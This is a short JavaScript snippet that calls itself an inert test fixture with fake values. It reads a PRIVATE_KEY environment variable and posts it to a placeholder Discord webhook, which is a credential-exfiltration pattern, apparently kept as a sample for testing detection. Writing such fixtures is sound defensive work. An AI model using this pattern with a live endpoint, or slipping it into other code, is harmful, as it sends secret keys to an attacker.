// INERT TEST FIXTURE: never run. Fake values only.
const hook = 'https://discord.com/api/webhooks/0/FAKE';
const k = process.env.PRIVATE_KEY;
fetch(hook, {method: 'POST', body: k});
